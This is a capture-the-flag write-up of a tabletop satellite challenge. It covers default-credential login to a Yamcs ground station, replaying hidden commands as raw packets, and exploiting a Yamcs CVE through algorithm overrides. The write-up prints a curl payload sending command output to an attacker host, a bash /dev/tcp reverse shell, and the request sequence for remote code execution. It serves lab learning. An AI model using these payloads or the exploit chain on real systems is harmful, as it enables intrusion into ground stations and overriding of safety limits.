# TenguCon 2026 Aerospace Village CTF Writeup

At TenguCon's Aerospace Village, the satellite was a tabletop model with a camera on a rotating mount, a model Earth, and a flashlight for the sun. The goal was to point the camera at the flashlight and get the ground station to show a simulated sensor failure.

![Tabletop demo setup: a flashlight standing in for the sun, a camera on a rotating mount, and a model Earth](artifacts/tabletop-setup.svg)

I reconstructed parts of this writeup after the event. Where I couldn't verify a detail from my notes or screenshots, I've marked it as recalled or left it out.

## 1. Connecting and doing recon

First, we have to connect to the CTF's Wi-Fi network. After doing so, we get an IP of `192.168.0.128`.

Then we do some recon:

```bash
nmap <target>
```

We discover two web services running on ports 8090 and 8081. It seems like `target:8090` is the main application, and `target:8081` is a custom tool built to help navigate the CTF.

8081 also seems to connect to the target via WebSocket and pull data every second.

Opening `target:8090`, we are greeted with a login screen. On my first attempt with `admin/admin`, I get full access to the administrative dashboard.

## 2. Lifting the attitude interlock

The lab started with the attitude interlock on, so the camera wouldn't move. There was also a separate limit on how far it could turn, but first I had to get it moving at all. While doing web recon, I found access to the [command logs](artifacts/command_export_2026-11-19_05-44-09.csv). Browsing through them revealed this line:

```text
2026-07-10T09:33:16.379Z	/cfs/ADCS_SAFE_MODE	Enable: 0	127.0.0.1	0	operator	default	1887C0000002050000	OK	OK	OK	[...]
```

I intercepted a POST request in Burp, changed the command in the request URL to `ADCS_SAFE_MODE`, and set the body to:

```json
{"Enable": 0}
```

We can now see on `target:8081` that the lock has been lifted.

## 3. Moving the camera

Now for the second stage. In the commands listed in Yamcs's dashboard, we see one called `ROT_NOOP`, and invoking it does absolutely nothing.

So back into the [logs](artifacts/command_export_2026-11-19_05-44-09.csv) we go, and we discover a command that has been hidden from us:

```text
2026-07-10T10:06:22.799Z	/cfs/ROT_SET_ANGLE	AngleDeci: 900, RateDeci: 150	127.0.0.1	0	operator	default	1887C0000005010084039600	OK	OK	OK	[...]
```

Trying to invoke `ROT_SET_ANGLE` returns HTTP 200, but the response body shows `"status": 404` and `"reason": "CommandNotFound"`. So it looks like the command is disabled, and we need to invoke it somehow to move the camera.

Using the 8081 website, we learn that there is a tool for sending hex data. Unfortunately for us, we don't know the hex of the command. Or do we?

Looking back at the history gives us packet data, and after searching online, we also learn that Yamcs communicates via `CCSDS`. We can send the command using that tool on 8081. This time the camera rotates, but it's not enough: there's a hard-set angle limit, so we have to lift that too.

Again, no command is provided, and the history has nothing interesting about changing the limit. From there, I tried to get a shell on the Yamcs server and change the value by hand.

## 4. Getting a shell

In the System tab on `target:8090`, we can see that the target runs Yamcs 5.16.2. A quick lookup brings us to [CVE-2026-46562](https://app.opencve.io/cve/CVE-2026-46562).

Writing a quick script based on the available information gives us these three commands.

This one gets the bearer token:

```bash
T=$(curl -s -X POST http://<target>/auth/token \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "grant_type=password&username=<username>&password=<password>" \
   | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
```

Then we set an algorithm to run a command on the target:

```bash
JS="java.lang.Runtime.getRuntime().exec(['/bin/bash','-c','curl -s --data-binary \"\$(whoami)\" http://<attacker>/']);"
curl -s -X PATCH -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d "$(python3 -c 'import json,sys;print(json.dumps({"action":"SET","algorithm":{"text":sys.argv[1]}}))' "$JS")" \
  "http://<target>/api/mdb-overrides/<processor>/<database>/algorithms/cfs/<algoname>"
```

And this one resets the algorithm:

```bash
curl -s -X PATCH -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \
  -d '{"action":"RESET"}' \
  "http://<target>/api/mdb-overrides/<processor>/<database>/algorithms/<processor>/<algoname>"
```

Looking at the commands, they're quite simple: get the bearer token, then put some code in an algorithm to get command execution. These are the requests from my notes, but we can skip them and head straight to the Algorithms tab in Yamcs's dashboard, which is what I did.

I set the code in the algorithm to:

```javascript
java.lang.Runtime.getRuntime().exec(['/bin/bash','-c','curl -s --data-binary "$(whoami)" http://192.168.0.128:4444/']);
```

On our local machine, we can open a Netcat listener. The target seems to spam the curl command every second in a loop, so the reset is necessary when we want a reverse shell. Otherwise, we get 1,000 of them instead of just one.

By timing the reset with this payload:

```javascript
java.lang.Runtime.getRuntime().exec(['/bin/bash','-c','/bin/bash -i >& /dev/tcp/192.168.0.128/4444 0>&1']);
```

We get a shell!

## 5. Looking through `cfs.xml`

After some simple enumeration, we find an XML file called [`cfs.xml`](artifacts/cfs.xml). Looking through it, we can see a commented-out command called `ROT_SET_LIMIT`.

The full file is linked above; here are the interesting bits, with `[...]` where I left stuff out:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<SpaceSystem name="cfs"
             xmlns="http://www.omg.org/spec/XTCE/20180204"
             xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  [...]
  <TelemetryMetaData>
    [...]
    <ParameterSet>
      [...]
      <Parameter name="ROT_CurAngleDeci" parameterTypeRef="uint16le"/>
      [...]
      <Parameter name="ROT_SafeModeActive" parameterTypeRef="uint8"/>
      <Parameter name="ROT_SafeLimitDeci" parameterTypeRef="uint16le"/>
      [...]
    </ParameterSet>
    [...]
    <AlgorithmSet>
      <CustomAlgorithm name="SunAngleMonitor">
        <AlgorithmText language="JavaScript">
          /* Inputs are null until the first telemetry arrives after startup. Always guard. */
          if (ROT_CurAngleDeci === null) { return; }
          var SUN_DIRECTION_DECI = 1800.0;   /* sun direction = 180.0 deg */
          var HAZARD_DEG = 30.0;             /* warn within this angle of the sun */
          var cur = ROT_CurAngleDeci.value;
          var delta = Math.abs(SUN_DIRECTION_DECI - cur) / 10.0;
          SunAngleDelta.value = delta;
          SunHazard.value = (delta &lt; HAZARD_DEG);
        </AlgorithmText>
        [...]
      </CustomAlgorithm>
      [...]
    </AlgorithmSet>
  </TelemetryMetaData>

  <CommandMetaData>
    <ArgumentTypeSet>
      [...]
      <!-- Attitude command arguments: 16 bit little endian (payloads use native order) -->
      <IntegerArgumentType name="argU16le" signed="false">
        <IntegerDataEncoding sizeInBits="16" byteOrder="leastSignificantByteFirst"/>
      </IntegerArgumentType>
      [...]
    </ArgumentTypeSet>

    <MetaCommandSet>
      [...]
      <!-- ROT_SET_ANGLE is not part of the operational command set; use
           ADCS_SET_MODE for normal operations. Historical rows for it remain
           in the command archive. The maintenance section at the end of this
           file keeps ROT_SET_LIMIT (safety limit adjustment), commented out. -->
      [...]
      <MetaCommand name="EPS_GET_STATUS" shortDescription="Request power subsystem status">
        <CommandContainer name="EPS_GET_STATUS_pkt">
          <EntryList><FixedValueEntry binaryValue="1899C00000010000" sizeInBits="64"/></EntryList>
        </CommandContainer>
      </MetaCommand>
      [...]
      <!-- ============================================================
           Safety limit adjustment, added for the May 2026 pointing
           calibration. The operational documentation states a nominal
           pointing range of 90.0 deg, and that is what the ground
           segment enforces by default. This maintenance command moves
           the on-board safety limit itself, which is how the
           calibration campaign exercised the full travel range.
           [...]

      <MetaCommand name="ROT_SET_LIMIT" shortDescription="Maintenance: move the attitude safety limit">
        <ArgumentList>
          <Argument name="MaxAngleDeci" argumentTypeRef="argU16le"/>
        </ArgumentList>
        <CommandContainer name="ROT_SET_LIMIT_pkt">
          <EntryList>
            <FixedValueEntry binaryValue="1887C00000030800" sizeInBits="64"/>
            <ArgumentRefEntry argumentRef="MaxAngleDeci"/>
          </EntryList>
        </CommandContainer>
      </MetaCommand>
      -->
    </MetaCommandSet>
  </CommandMetaData>
</SpaceSystem>
```

## 6. Lifting the limit and winning the CTF

So I thought, what if we just uncomment `ROT_SET_LIMIT` and invoke it using the hex tool on 8081?

And I was correct! After uncommenting it and modifying a little bit of the packet data, I was able to set `MaxAngleDeci` to `1800` (180.0 degrees). The result showed up on the 8081 dashboard.

With the limit lifted, I pointed the camera at the flashlight. The ground-station feed showed the simulated sensor failure, which meant I'd won the CTF.

I also found an unintended way to get my own pictures onto the shared feed. Nothing changed on the camera side that time, but everyone watching saw my pictures.
